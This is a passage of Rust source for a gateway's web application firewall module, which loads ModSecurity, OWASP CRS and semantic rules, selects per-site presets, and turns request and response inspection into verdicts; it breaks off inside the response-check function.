//! The web application firewall: wafi-modsec (a ModSecurity v3 engine)
//! running the gateway's built-in engine settings, the OWASP CRS and the
//! semantic engine's rules (`@detectSemantic`), each switched in `[waf]`,
//! plus any rule files of the operator's.
//!
//! Evaluation happens in two places:
//! * request line and headers, before authentication (CRS early blocking),
//!   for every public request;
//! * the request body, after authentication, for completion requests — so
//!   unauthenticated traffic cannot make the gateway parse large bodies.
//!
//! The mode of each capability is the security policy's, per site and
//! route (`waf.mode`, `waf.crs.mode`, `waf.semantic.mode`, #175): `detect`
//! records what would have been blocked without blocking.

use std::collections::HashMap;
use std::hash::{BuildHasher, Hash, Hasher};
use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::{Arc, Mutex, OnceLock};

use anyhow::Context;
use serde::Deserialize;
use wafi_http_types::HeaderMap;
use wafi_modsec::ModSecurity;
use wafi_modsec::engine::RuleAction;
use wafi_modsec::engine::persistent::CollectionStore;
use wafi_modsec::engine::phase::Phase;

pub use crate::mode::Mode;
use crate::scope::ScopeKey;

mod logging;
mod trace;
use logging::Tx;
pub use trace::{Matched, Trace};

/// The persistent collections (IP, SESSION, ...) outlive a rule reload: every
/// engine this process loads keeps them in one store, made with the first
/// rule set's `SecCollectionTimeout`.
static COLLECTIONS: OnceLock<Arc<CollectionStore>> = OnceLock::new();

/// The process's persistent collections, once rules have loaded.
pub(crate) fn collection_store() -> Option<Arc<CollectionStore>> {
    COLLECTIONS.get().cloned()
}

/// `[waf]`: the rules loaded. How each site and route uses them (modes,
/// tuning) is the security policy's.
#[derive(Clone, Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WafConfig {
    /// The OWASP CRS directory: `crs-setup.conf.example` and `rules/*.conf`
    /// (the packages install it at /usr/share/wafi/coreruleset; `wafi-gateway
    /// waf update-crs` replaces it). Absent: no CRS.
    #[serde(default)]
    pub crs: Option<PathBuf>,
    /// The semantic engine's rules (built in: `waf/semantic.conf`), on by
    /// default.
    #[serde(default = "yes")]
    pub semantic: bool,
    /// Rule files loaded after the CRS setup and the tuning, before the CRS
    /// rules (CRS's REQUEST-900 slot: settings such as a paranoia level or
    /// argument limits, exclusions); glob patterns allowed.
    #[serde(default)]
    pub before_crs: Vec<PathBuf>,
    /// Rule files loaded last (glob patterns allowed).
    #[serde(default)]
    pub rules: Vec<PathBuf>,
}

fn yes() -> bool {
    true
}

impl WafConfig {
    /// The built-in engine settings and `rules`, for tests that load their
    /// own.
    pub fn bare(rules: Vec<PathBuf>) -> Self {
        Self {
            crs: None,
            semantic: false,
            before_crs: Vec::new(),
            rules,
        }
    }
}

/// The built-in rule files (crates/wafi-core/waf/).
pub mod builtin {
    /// Engine settings: body access and processors, and the body-error
    /// rules of modsecurity.conf-recommended (200002-200016).
    pub const ENGINE: &str = include_str!("../waf/engine.conf");
    /// 200005 and 200015, refusing a request a regex search gave up on:
    /// after every other rule.
    pub const LIMITS: &str = include_str!("../waf/limits.conf");
    /// The semantic engine's rules (210001-210033, the ids of engine.conf's
    /// CSP report rules among them).
    pub const SEMANTIC: &str = include_str!("../waf/semantic.conf");
    /// How the CRS and the semantic rules decide together (210010 and the
    /// rules that block alone), before the CRS rules when both run.
    pub const CRS_SEMANTIC: &str = include_str!("../waf/crs-semantic.conf");
    /// What a scope's capability in `detect` would have blocked (#175):
    /// after the semantic rules, and after the CRS's request and response
    /// blocking evaluations.
    pub const MODES_SEMANTIC: &str = include_str!("../waf/modes-semantic.conf");
    pub const MODES_CRS_REQUEST: &str = include_str!("../waf/modes-crs-request.conf");
    pub const MODES_CRS_RESPONSE: &str = include_str!("../waf/modes-crs-response.conf");
}

/// The rules that record what a capability in `detect` would have blocked
/// ([`builtin::MODES_SEMANTIC`], ...): a transaction without an
/// intervention in which one matched is a verdict that does not refuse.
const DETECT_MARKERS: std::ops::RangeInclusive<u32> = 210_101..=210_119;

/// A request the rules would reject.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Verdict {
    /// What would have rejected it is a capability in `detect` (the
    /// scope's semantic rules or CRS): recorded, never refused, whatever
    /// the scope's `waf.mode`.
    pub detect_only: bool,
    /// Not refused outright: a rule whose action is `challenge` matched
    /// (and nothing refuses), so the client must pass the browser challenge.
    pub challenge: bool,
    pub status: u16,
    /// Attack rules that matched (CRS bookkeeping rules omitted).
    pub rules: Vec<String>,
    /// What each rule matched, where its log data says (CRS: `... found
    /// within ARGS:comment: ...`): rule, variable.
    pub variables: Vec<(String, String)>,
    /// What the semantic rules found.
    pub findings: Vec<Finding>,
}

/// A semantic finding of a verdict: where and what, without the value.
#[derive(Clone, Debug, Default, PartialEq, Eq, serde::Serialize)]
pub struct Finding {
    /// The inspection rule.
    pub rule: String,
    /// The variable, as `ARGS:html`; the client names it.
    pub variable: String,
    pub construct: String,
    pub language: &'static str,
    /// The tag an exclusion of this finding names (`attack-xss`).
    pub class: &'static str,
    /// The decoding steps to the construct, empty when it was as sent.
    #[serde(skip_serializing_if = "String::is_empty")]
    pub decode: String,
}

impl Finding {
    fn of(finding: &wafi_modsec::engine::SemanticFinding) -> Self {
        let mut variable: String = finding
            .variable
            .chars()
            .map(|c| if c.is_control() { '?' } else { c })
            .collect();
        variable.truncate(variable.floor_char_boundary(200));
        Self {
            rule: finding.rule_id.clone().unwrap_or_default(),
            variable,
            construct: finding.construct.clone(),
            language: finding.language,
            class: finding.class,
            decode: finding.decode.clone(),
        }
    }
}

/// `ARGS:html xss.script_tag (xss, url)`: findings as a log line names them.
impl std::fmt::Display for Finding {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        let Self {
            variable,
            construct,
            language,
            decode,
            ..
        } = self;
        write!(f, "{variable} {construct} ({language}")?;
        if !decode.is_empty() {
            write!(f, ", decoded {decode}")?;
        }
        f.write_str(")")
    }
}

/// The variable a CRS rule's log data names (`found within ARGS:q:`).
pub fn matched_variable(data: &str) -> Option<String> {
    let rest = &data[data.find("found within ")? + "found within ".len()..];
    // `ARGS:q: value`, `REQUEST_HEADERS:User-Agent: value`, `REQUEST_URI: x`.
    let end = rest.find(": ").unwrap_or(rest.len());
    let variable = rest[..end].trim();
    (!variable.is_empty() && variable.len() <= 200 && !variable.contains(' '))
        .then(|| variable.to_string())
}

pub struct Waf {
    engine: ModSecurity,
    /// Whether the semantic rules are loaded: the API guards judge streamed
    /// values with them only then.
    pub semantic: bool,
    /// The engine preset of each scope the tuning names (`None`: the scope
    /// runs none); empty when every scope runs the default's.
    presets: HashMap<ScopeKey, Option<u16>>,
    /// The preset of requests no site takes, if there is one.
    default_preset: Option<u16>,
    /// Whether any rule is a virtual patch's: only then is a blocked
    /// request's list of matched rules searched for one.
    patched: bool,
    /// Whether each request's transaction runs the logging phase
    /// ([`Waf::logs`]).
    logs: bool,
    /// Last, so that it drops once the engine above is freed.
    _release: crate::ext::ReleaseOnDrop,
}

/// Phase 1 of a request whose body is inspected later
/// ([`Waf::check_head_keeping`]), so that the body phase goes on with it
/// rather than evaluating the head again ([`Waf::check_body_after`]); once
/// the body phase has run, the same transaction waits for the response
/// phases ([`Waf::check_response`]), which then neither replay phases 1 and
/// 2 nor parse the request body again. Kept in the request's extensions: it
/// belongs to that request alone, and is dropped with it.
#[derive(Clone)]
pub struct PendingHead(Arc<Mutex<Option<Kept>>>);

/// A request's transaction kept between phases: the head's fingerprint, the
/// transaction, and whether phase 2 (the body) has run on it.
type Kept = (u64, Tx, bool);

/// Snapshot of the unmodified client wire headers preserved across ingress
/// `Connection`-nominated header stripping so deferred WAF Phase 2
/// (`WafBodyPending` / `PendingHead`) and Phase 3/4 inspection still see the
/// exact headers observed during Phase 1.
#[derive(Clone)]
pub struct WafWireHeaders(pub HeaderMap);

/// Return the preserved pre-strip wire headers when present in `extensions`,
/// falling back to `headers`.
pub fn wire_headers<'a>(
    headers: &'a HeaderMap,
    extensions: &'a wafi_http_types::Extensions,
) -> &'a HeaderMap {
    extensions.get::<WafWireHeaders>().map_or(headers, |w| &w.0)
}

/// What phase 1 read of a request (and the scope whose preset it ran),
/// hashed with a key random per process: a body phase whose head differs
/// (a later step changed a header) evaluates the head again, as it did
/// before phase 1 was kept.
fn head_fingerprint(head: &RequestHead<'_>) -> u64 {
    static KEY: OnceLock<std::collections::hash_map::RandomState> = OnceLock::new();
    let mut h = KEY.get_or_init(Default::default).build_hasher();
    (
        head.method,
        head.uri,
        head.version,
        head.authority,
        head.peer,
        head.scope,
    )
        .hash(&mut h);
    for (name, value) in head.headers {
        (name.as_str(), value.as_bytes()).hash(&mut h);
    }
    h.finish()
}

/// Values a GraphQL or gRPC guard projected from a request (`GQL_ARG:*`,
/// `GQL_VAR:*`, `GRPC_FIELD:*`, name and value), for the WAF's `GQL_ARGS`,
/// `GQL_VARS` and `GRPC_FIELDS` (#151).
pub type ProtocolValues = Arc<[(String, String)]>;

fn add_protocol_values(
    tx: &mut wafi_modsec::engine::Transaction,
    values: &[(String, String)],
) -> wafi_modsec::Result<()> {
    for (name, value) in values {
        if name == crate::api::kinds::VALUE_NAME {
            // The API operation's declared field kinds (`api::kinds`), for
            // the generated rules; no client value reaches `TX`.
            use wafi_modsec::variables::MutableCollection;
            tx.tx_mut()
                .set(crate::api::kinds::TX_KINDS.into(), value.clone());
        } else {
            tx.add_protocol_value(name, value)?;
        }
    }
    Ok(())
}

/// Asks, message by message, whether a gRPC message's text fields could
/// matter to a rule, running only the rules that read them.
pub(crate) struct MessageProbe(wafi_modsec::engine::Transaction);

impl MessageProbe {
    pub(crate) fn could_match(&mut self, values: &[(String, String)]) -> bool {
        self.0.clear_protocol_values();
        add_protocol_values(&mut self.0, values).is_err() || self.0.protocol_values_could_match()
    }
}

/// The request line and headers as seen on the wire.
pub struct RequestHead<'a> {
    pub method: &'a str,
    /// Path and query, still percent-encoded.
    pub uri: &'a str,
    pub version: &'a str,
    pub headers: &'a HeaderMap,
    /// HTTP/2 `:authority`. HTTP/2 requests carry no Host header; the rules
    /// expect one, so it is supplied from here when absent.
    pub authority: Option<&'a str>,
    pub peer: SocketAddr,
    /// The site and route the router resolved for the request: its
    /// profile's preset ([`Waf::preset`]). `None`: no site takes it.
    pub scope: Option<&'a ScopeKey>,
}

/// Real detections are CRS rules 911100–944999 (requests) and 950100–956999
/// (responses) whose last three digits are at least 100; lower suffixes are
/// paranoia-level markers, 949xxx/959xxx the scoring bookkeeping. The
/// request-body checks of engine.conf and the regex limits of limits.conf
/// (200002–200016, the ids of modsecurity.conf-recommended) and the
/// semantic rules' verdicts
/// (210004/210005: a finding, 210101/210102 the same in `detect`; with
/// `block_at = "high"`, 210015/210016 for a budget hit and 210103/210104
/// recording a Medium finding; their inspection rules 210001–210003 also log incomplete inspections, which
/// are not detections) and a refused upload (`waf.uploads`, 210120, or
/// 210110 in `detect`) are detections too, as is any virtual patch's match.
fn attack_rule(id: &str) -> bool {
    id.parse::<u32>().is_ok_and(|n| {
        (((911_000..945_000).contains(&n) || (950_000..957_000).contains(&n)) && n % 1000 >= 100)
            || (200_002..=200_016).contains(&n)
            || (210_004..=210_005).contains(&n)
            || (210_015..=210_016).contains(&n)
            || (210_101..=210_104).contains(&n)
            || n == 210_110
            || n == 210_120
    }) || patch_rule(id)
}

/// A virtual patch's SecLang rule (their ids have a range of their own). One
/// in `detect` passes, so its match alone makes a verdict that does not
/// refuse, as a [`DETECT_MARKERS`] rule does.
fn patch_rule(id: &str) -> bool {
    id.parse::<u64>()
        .is_ok_and(|n| crate::security::patches::VIRTUAL_PATCH_RULE_ID_RANGE.contains(&n))
}

/// The rule a verdict names when the engine could not evaluate the
/// request ([`engine_error`]). Not a SecLang rule (their ids are numbers),
/// so it is no attack rule ([`attack_rule`]), no exclusion or
/// `disable_rules` entry can name it, and it has no matched variable (no
/// exclusion is suggested for it); it appears as itself in the logs, the
/// security events and the `waf_rules` metric. Only the scope's `waf.mode`
/// (`detect`: recorded, not refused) lets such a request through.
pub const ENGINE_ERROR: &str = "engine-error";

/// The verdict of a request phase the engine could not evaluate (an `Err`
/// from the transaction): refused, failing closed as an unreadable body
/// does (200002), rather than letting an uninspected request through. The
/// caller applies the scope's `waf.mode` as for any verdict.
///
/// What can fail: in `wafi-modsec` the request calls (`process_uri`,
/// `add_request_header_bytes`, `append_request_body`) return `Ok`, and
/// `process_request_headers`/`process_request_body` fail only if rule
/// evaluation does, which turns a regex error into `MSC_PCRE_ERROR` and a
/// body it cannot parse into `REQBODY_ERROR` rather than an `Err`. The
/// reachable error is a protocol value with an unknown name
/// (`add_protocol_value`: a guard's bug); this keeps the others closed
/// should they start failing.
fn engine_error(error: &str) -> Verdict {
    tracing::warn!(error = %error, "WAF could not evaluate the request: refused");
    Verdict {
        detect_only: false,
        challenge: false,
        status: 403,
        rules: vec![ENGINE_ERROR.to_string()],
        variables: Vec::new(),
        findings: Vec::new(),
    }
}

impl Waf {
    /// Load the rules, in this order: the built-in engine settings, the
    /// request body limit (`body_limit`: the largest a site accepts), the
    /// CRS's setup, `tuning` (generated SecLang: the presets of the
    /// policy's profiles, response inspection, virtual patches),
    /// `before_crs`, with the semantic rules how the two decide together
    /// (crs-semantic.conf), the CRS rules with the semantic rules before
    /// its blocking evaluation (REQUEST-949, so their anomaly score counts
    /// in it), then the operator's `rules`. Without the CRS, the semantic
    /// rules come after the tuning. The rules recording what a capability
    /// in `detect` would have blocked follow the semantic rules and the
    /// CRS's blocking evaluations.
    /// The scopes of the tuning's presets are read from its comments
    /// (`waf_tuning::PRESET_MAP`).
    pub fn load(config: &WafConfig, body_limit: usize, tuning: &str) -> anyhow::Result<Self> {
        let directives = Self::directives(config, body_limit, tuning)?;
        let engine = ModSecurity::from_string(&directives)
            .map_err(|e| anyhow::anyhow!("loading WAF rules: {e}"))?;
        // The rules were prepared on several threads; what they freed stays
        // with the allocator until handed back (16 MiB of resident memory
        // with CRS).
        crate::ext::release_memory();
        let store = COLLECTIONS.get_or_init(|| std::sync::Arc::clone(engine.collections()));
        let engine = engine.with_collections(std::sync::Arc::clone(store));
        // `@rbl`, answered from a cache that never waits on DNS.
        let engine = match crate::dns::RblCache::system() {
            Some(cache) => engine.with_dns_resolver(std::sync::Arc::new(cache)),
            None => engine,
        };
        anyhow::ensure!(engine.rule_count() > 0, "WAF rule set is empty");
        let mut presets = HashMap::new();
        let mut default_preset = None;
        for line in tuning.lines() {
            let Some(entry) = line.strip_prefix(crate::security::waf_tuning::PRESET_MAP) else {
                continue;
            };
            let mut words = entry.split_whitespace();
            let (Some(name), Some(kind)) = (words.next(), words.next()) else {
                anyhow::bail!("malformed preset line {line:?}");
            };
            let preset = match name {
                crate::security::waf_tuning::NO_PRESET => None,
                name => Some(
                    engine
                        .preset(name)
                        .with_context(|| format!("preset {name} has no rules"))?,
                ),
            };
            match (kind, words.next(), words.next(), words.next()) {
                ("scope", Some(site), route, None) => {
                    let scope = match route {
                        Some(route) => ScopeKey::route(site, route),
                        None => ScopeKey::site(site),
                    };
                    presets.insert(scope, preset);
                }
                ("default", None, None, None) => default_preset = preset,
                _ => anyhow::bail!("malformed preset line {line:?}"),
            }
        }
        let distinct: std::collections::HashSet<u16> = presets
            .values()
            .chain(std::iter::once(&default_preset))
            .flatten()
            .copied()
            .collect();
        tracing::info!(
            rules = engine.rule_count(),
            presets = distinct.len(),
            "WAF loaded"
        );
        // Every scope running the same preset (or none): no lookup.
        if presets.values().all(|p| *p == default_preset) {
            presets.clear();
        }
        let patched = Phase::ALL.iter().any(|&phase| {
            let rules = engine.ruleset().rules_for_phase(phase);
            rules
                .iter()
                .any(|r| r.id.as_deref().is_some_and(patch_rule))
        });
        let mut waf = Self {
            _release: crate::ext::ReleaseOnDrop,
            logs: false,
            patched,
            engine,
            semantic: config.semantic,
            presets,
            default_preset,
        };
        // Not the warm-up's requests.
        waf.warm_up();
        waf.logs = waf.engine.ruleset().logging_has_effect();
        Ok(waf)
    }

    /// The loaded rules that can never match.
    pub fn dead_rules(&self) -> Vec<wafi_modsec::DeadRule> {
        self.engine.ruleset().dead_rules()
    }

    /// The engine presets in use (each distinct effective WAF profile is
    /// one), and the rules each one's transactions take over prepared.
    pub fn presets(&self) -> Vec<(String, usize)> {
        let ruleset = self.engine.ruleset();
        let mut out: Vec<(String, usize)> = ruleset
            .presets()
            .map(|name| {
                let preset = self.engine.preset(name);
                (
                    name.to_string(),
                    self.engine.prepared_rule_count_for(preset),
                )
            })
            .collect();
        out.sort();
        out
    }

    /// The SecLang [`load`](Self::load) loads.
    pub fn directives(
        config: &WafConfig,
        body_limit: usize,
        tuning: &str,
    ) -> anyhow::Result<String> {
        fn include(out: &mut String, path: &std::path::Path) -> anyhow::Result<()> {
            let text = path.to_str().context("rule paths must be UTF-8")?;
            anyhow::ensure!(!text.contains('"'), "rule path contains a quote");
            out.push_str(&format!("Include \"{text}\"\n"));
            Ok(())
        }
        let mut out = String::new();
        out.push_str(builtin::ENGINE);
        out.push_str(&format!("\nSecRequestBodyLimit {body_limit}\n"));
        let crs_rules = match &config.crs {
            Some(dir) => {
                let pattern = dir.join("rules/*.conf");
                let pattern = pattern.to_str().context("rule paths must be UTF-8")?;
                let mut files = wafi_common::glob::glob(pattern)
                    .with_context(|| format!("listing {pattern}"))?;
                files.sort();
                anyhow::ensure!(
                    files.iter().any(|f| f
                        .file_name()
                        .is_some_and(|n| n == "REQUEST-901-INITIALIZATION.conf")),
                    "{} is not an OWASP CRS directory (no rules/REQUEST-901-INITIALIZATION.conf)",
                    dir.display()
                );
                include(&mut out, &dir.join("crs-setup.conf.example"))?;
                Some(files)
            }
            None => None,
        };
        out.push_str(tuning);
        out.push('\n');
        for path in &config.before_crs {
            include(&mut out, path)?;
        }
        if crs_rules.is_some() && config.semantic {
            out.push_str(builtin::CRS_SEMANTIC);
            out.push('\n');
        }
        let mut semantic = config.semantic.then_some(builtin::SEMANTIC);
        let push = |out: &mut String, text: &str| {
            out.push_str(text);
            out.push('\n');
        };
        for file in crs_rules.iter().flatten() {
            let name = file.file_name().and_then(|n| n.to_str()).unwrap_or("");
            if name.starts_with("REQUEST-949")
                && let Some(text) = semantic.take()
            {
                push(&mut out, text);
                push(&mut out, builtin::MODES_SEMANTIC);
            }
            include(&mut out, file)?;
            if name.starts_with("REQUEST-949") {
                push(&mut out, builtin::MODES_CRS_REQUEST);
            } else if name.starts_with("RESPONSE-959") {
                push(&mut out, builtin::MODES_CRS_RESPONSE);
            }
        }
        if let Some(text) = semantic {
            push(&mut out, text);
            push(&mut out, builtin::MODES_SEMANTIC);
        }
        for path in &config.rules {
            include(&mut out, path)?;
        }
        push(&mut out, builtin::LIMITS);
        Ok(out)
    }

    /// Exercise the rule set once so lazily compiled patterns are ready
    /// before real traffic arrives.
    fn warm_up(&self) {
        let mut headers = HeaderMap::new();
        headers.insert("content-type", "application/json".parse().unwrap());
        headers.insert("user-agent", "wafi-warmup".parse().unwrap());
        let peer = "127.0.0.1:1".parse().unwrap();
        for (uri, body) in [
            ("/v1/models?warm=1", None),
            (
                "/v1/chat/completions",
                Some(&br#"{"model":"m","messages":[{"role":"user","content":"x"}]}"#[..]),
            ),
            ("/v1/other", Some(&br#"{"q":"warm"}"#[..])),
        ] {
            let head = RequestHead {
                method: "POST",
                uri,
                version: "HTTP/1.1",
                headers: &headers,
                authority: None,
                peer,
                scope: None,
            };
            let _ = match body {
                Some(body) => self.check_body(&head, body),
                None => self.check_head(&head),
            };
        }
    }

    pub(crate) fn transaction(&self, head: &RequestHead<'_>) -> Result<Tx, String> {
        self.transaction_with(head, |_| {})
    }

    /// [`transaction`](Self::transaction), `prepare`d before phase 1.
    fn transaction_with(
        &self,
        head: &RequestHead<'_>,
        prepare: impl FnOnce(&mut Tx),
    ) -> Result<Tx, String> {
        let mut tx = Tx::new(
            self.engine.new_transaction_with_preset(self.preset(head)),
            self.logs,
        );
        if head.scope.is_some_and(|s| s.tap) {
            // Mirrored traffic counts apart from inline traffic.
            static TAP: std::sync::OnceLock<
                std::sync::Arc<wafi_modsec::engine::persistent::CollectionStore>,
            > = std::sync::OnceLock::new();
            tx.set_collection_store(std::sync::Arc::clone(TAP.get_or_init(Default::default)));
        }
        prepare(&mut tx);
        tx.set_client_addr(&head.peer.ip().to_string(), head.peer.port());
        tx.process_uri(head.uri, head.method, head.version)
            .map_err(|e| e.to_string())?;
        for (name, value) in head.headers {
            tx.add_request_header_bytes(name.as_str().as_bytes(), value.as_bytes())
                .map_err(|e| e.to_string())?;
        }
        if !head.headers.contains_key(wafi_http_types::header::HOST)
            && let Some(authority) = head.authority
        {
            tx.add_request_header("Host", authority)
                .map_err(|e| e.to_string())?;
        }
        tx.process_request_headers().map_err(|e| e.to_string())?;
        Ok(tx)
    }

    /// The engine, for tests that look into transactions.
    #[cfg(test)]
    pub(crate) fn engine(&self) -> &ModSecurity {
        &self.engine
    }

    /// The preset of the request's scope: the site and route the router
    /// resolved (#175), never the Host header or path again, so the WAF and
    /// the handler agree on where the request goes. A route the tuning does
    /// not name takes its site's; a request no site takes, the default.
    fn preset(&self, head: &RequestHead<'_>) -> Option<u16> {
        if self.presets.is_empty() {
            return self.default_preset;
        }
        let Some(scope) = head.scope else {
            return self.default_preset;
        };
        match self.presets.get(scope) {
            Some(preset) => *preset,
            None if scope.route.is_some() => self
                .presets
                .get(&ScopeKey::site(scope.site.clone()))
                .copied()
                .unwrap_or(self.default_preset),
            None => self.default_preset,
        }
    }

    fn verdict(&self, tx: &wafi_modsec::engine::Transaction) -> Option<Verdict> {
        self.verdict_since(tx, 0, 0, 0)
    }

    /// The verdict of a transaction's last phase: its intervention, else a
    /// matched `challenge` rule, else what a capability in `detect` or a
    /// `log` rule recorded. Phase 1 alone (a body phase follows) reports
    /// only what refuses or challenges ([`Self::head_verdict`]): a detection
    /// is reported once, with the request's verdict.
    fn verdict_since(
        &self,
        tx: &wafi_modsec::engine::Transaction,
        msg_start: usize,
        matched_start: usize,
        finding_start: usize,
    ) -> Option<Verdict> {
        let passed = tx.intervention().is_none();
        let actions: Vec<(&str, RuleAction)> = tx.rule_actions_since(matched_start).collect();
        let challenge = passed && actions.iter().any(|(_, a)| *a == RuleAction::Challenge);
        let detect_only = passed && !challenge;
        let matched = || tx.matched_rule_ids(matched_start);
        if detect_only
            && actions.is_empty()
            && !matched().any(|id| {
                id.parse::<u32>().is_ok_and(|n| DETECT_MARKERS.contains(&n))
                    || (self.patched && patch_rule(id))
            })
        {
            return None;
        }
        let status = tx.intervention().map_or(403, |i| i.status);
        // Detections log a message with a severity; flow-control rules
        // (skips, setvars) do not.
        let mut rules: Vec<String> = Vec::new();
        let mut variables: Vec<(String, String)> = Vec::new();
        for message in &tx.messages()[msg_start..] {
            if let (Some(id), Some(_)) = (&message.rule_id, message.severity)
                && attack_rule(id)
            {
                if !rules.contains(id) {
                    rules.push(id.clone());
                }
                if let Some(variable) = message.data.as_deref().and_then(matched_variable)
                    && !variables.iter().any(|(r, v)| r == id && *v == variable)
                {
                    variables.push((id.clone(), variable));
                }
            }
        }
        if rules.is_empty() {
            rules = matched()
                .filter(|id| attack_rule(id))
                .map(str::to_string)
                .collect();
        }
        // A patch without a severity logs no message that counts above.
        if self.patched {
            for id in matched().filter(|id| patch_rule(id)) {
                if !rules.iter().any(|r| r == id) {
                    rules.push(id.to_string());
                }
            }
        }
        // Custom rules given an action are not `attack_rule`s.
        for (id, _) in actions {
            if !rules.iter().any(|r| r == id) {
                rules.push(id.to_string());
            }
        }
        Some(Verdict {
            detect_only,
            challenge,
            status: if status >= 400 { status } else { 403 },
            rules,
            variables,
            findings: tx.findings()[finding_start..]
                .iter()
                .map(Finding::of)
                .collect(),
        })
    }

    /// An intervention only: what ends a transaction before its body phase.
    /// A `challenge` match does not: a client that passed the challenge has
    /// the body inspected all the same.
    fn intervened(&self, tx: &wafi_modsec::engine::Transaction) -> Option<Verdict> {
        tx.intervention()?;
        self.verdict(tx)
    }

    /// What phase 1 reports when the body phase goes on with the
    /// transaction: an intervention, or a challenge.
    fn head_verdict(&self, tx: &wafi_modsec::engine::Transaction) -> Option<Verdict> {
        if tx.intervention().is_none() && !tx.has_rule_action(RuleAction::Challenge) {
            return None;
        }
        self.verdict(tx)
    }

    /// Phases 1 and 2 of a request without a body; the transaction is kept
    /// where the response phases run (`keep`) or the logging phase needs the
    /// response.
    pub(crate) fn check_bodyless(
        &self,
        head: &RequestHead<'_>,
        values: &[(String, String)],
        keep: bool,
    ) -> (Option<Verdict>, Option<PendingHead>) {
        if keep || self.logs {
            let (verdict, kept) = self.check_body_keeping_with(head, values);
            (verdict, Some(kept))
        } else {
            (self.check_body_with(head, b"", values), None)
        }
    }

    /// Phase 1 only: request line and headers (a body follows later). An
    /// engine error refuses the request ([`engine_error`]).
    pub fn check_head(&self, head: &RequestHead<'_>) -> Option<Verdict> {
        match self.transaction(head) {
            Ok(tx) => self.head_verdict(&tx),
            Err(e) => Some(engine_error(&e)),
        }
    }

    /// [`check_head`](Self::check_head), keeping the transaction for the
    /// body phase ([`check_body_after`](Self::check_body_after)).
    pub fn check_head_keeping(&self, head: &RequestHead<'_>) -> (Option<Verdict>, PendingHead) {
        match self.transaction(head) {
            Ok(tx) => {
                let verdict = self.head_verdict(&tx);
                let kept = (head_fingerprint(head), tx, false);
                (verdict, PendingHead(Arc::new(Mutex::new(Some(kept)))))
            }
            Err(e) => (Some(engine_error(&e)), PendingHead(Arc::default())),
        }
    }

    pub(crate) fn message_probe(&self) -> MessageProbe {
        MessageProbe(self.engine.new_transaction())
    }

    /// [`check_body`](Self::check_body) of a request without a body, keeping
    /// the transaction for the response phases
    /// ([`check_response`](Self::check_response)).
    pub fn check_body_keeping(&self, head: &RequestHead<'_>) -> (Option<Verdict>, PendingHead) {
        self.check_body_keeping_with(head, &[])
    }

    /// [`check_body_keeping`](Self::check_body_keeping) with the gateway's
    /// values ([`check_body_after_with`](Self::check_body_after_with)).
    pub fn check_body_keeping_with(
        &self,
        head: &RequestHead<'_>,
        values: &[(String, String)],
    ) -> (Option<Verdict>, PendingHead) {
        let (verdict, pending) = self.check_head_keeping(head);
        // A challenge leaves the rest of the request to be inspected; the
        // body phase's verdict holds the head's matches.
        let verdict = match verdict {
            Some(v) if !v.challenge => Some(v),
            head_challenge => self
                .check_body_after_with(head, b"", Some(&pending), values)
                .or(head_challenge),
        };
        (verdict, pending)
    }

    /// [`check_body`](Self::check_body), going on with the transaction phase
    /// 1 left in `pending` when it is this request's head, evaluated by these
    /// rules; the result is the one evaluating the head again would give.
    pub fn check_body_after(
        &self,
        head: &RequestHead<'_>,
        body: &[u8],
        pending: Option<&PendingHead>,
    ) -> Option<Verdict> {
        self.check_body_after_with(head, body, pending, &[])
    }

    /// [`check_body_after`](Self::check_body_after) with the values a
    /// GraphQL or gRPC guard projected from the request (`GQL_ARG:*`,
    /// `GQL_VAR:*`, `GRPC_FIELD:*`): phase 2's rules see them as `GQL_ARGS`,
    /// `GQL_VARS` and `GRPC_FIELDS` (#151).
    pub fn check_body_after_with(
        &self,
        head: &RequestHead<'_>,
        body: &[u8],
        pending: Option<&PendingHead>,
        values: &[(String, String)],
    ) -> Option<Verdict> {
        let fingerprint = head_fingerprint(head);
        // A transaction past its body phase is not this one's to go on with.
        let mut tx = match self.take_kept(pending, fingerprint) {
            Some((tx, false)) => tx,
            done => {
                if let Some((mut tx, _)) = done {
                    tx.logs = false;
                }
                return self.check_body_with(head, body, values);
            }
        };
        if let Some(v) = self.intervened(&tx) {
            return Some(v);
        }
        let result = tx
            .append_request_body(body)
            .and_then(|()| add_protocol_values(&mut tx, values))
            .and_then(|()| tx.process_request_body());
        match result {
            Ok(()) => {
                let verdict = self.verdict(&tx);
                // For the response phases, should they run.
                if let Some(pending) = pending
                    && let Ok(mut slot) = pending.0.lock()
                {
                    *slot = Some((fingerprint, tx, true));
                }
                verdict
            }
            Err(e) => Some(engine_error(&e.to_string())),
        }
    }

    /// The transaction `pending` keeps for this request (same head, same
    /// rules), and whether its body phase has run. Taken whatever it is: a
    /// transaction serves one phase once.
    fn take_kept(&self, pending: Option<&PendingHead>, fingerprint: u64) -> Option<(Tx, bool)> {
        let (f, mut tx, body_done) = pending?.0.lock().ok()?.take()?;
        if f != fingerprint || !std::ptr::eq(tx.ruleset(), self.engine.ruleset()) {
            // The request is evaluated anew, and that transaction logs it.
            tx.logs = false;
            return None;
        }
        Some((tx, body_done))
    }

    /// Response phases (3 and 4) for a request that was allowed: the request
    /// is replayed through phases 1 and 2 first so CRS state is initialised,
    /// then any inbound intervention is cleared so Phases 3 and 4 always run
    /// (even in Detect mode or when a Phase 1/2 rule matched).
    ///
    /// When `pending` keeps this request's transaction from the request
    /// phases, the response phases go on with it: phases 1 and 2 are not run
    /// again and the request body is not parsed again (the result is the
    /// replay's: the same rules over the same request). Otherwise the
    /// request is replayed.
    pub fn check_response(
        &self,
        head: &RequestHead<'_>,
        request_body: &[u8],
        status: u16,
        headers: &HeaderMap,
        body: &[u8],
        pending: Option<&PendingHead>,
    ) -> Option<Verdict> {
        let kept = self
            .take_kept(pending, head_fingerprint(head))
            .map(|(mut tx, body_done)| {
                if body_done {
                    return Ok(tx);
                }
                // Phase 1 only (no body phase ran): phase 2 here.
                tx.append_request_body(request_body)
                    .and_then(|()| tx.process_request_body())
                    .map(|()| tx)
                    .map_err(|e| e.to_string())
            });
        let replayed = || {
            self.transaction(head).and_then(|mut tx| {
                tx.append_request_body(request_body)
                    .map_err(|e| e.to_string())?;
                tx.process_request_body().map_err(|e| e.to_string())?;
                Ok(tx)
            })
        };
        let result = kept.unwrap_or_else(replayed).and_then(|mut tx| {
            // The request was already judged and admitted on the way in; clear
            // any inbound intervention and record the baseline message/rule
            // counts so Phase 3/4 rules always evaluate and report cleanly.
            tx.clear_intervention();
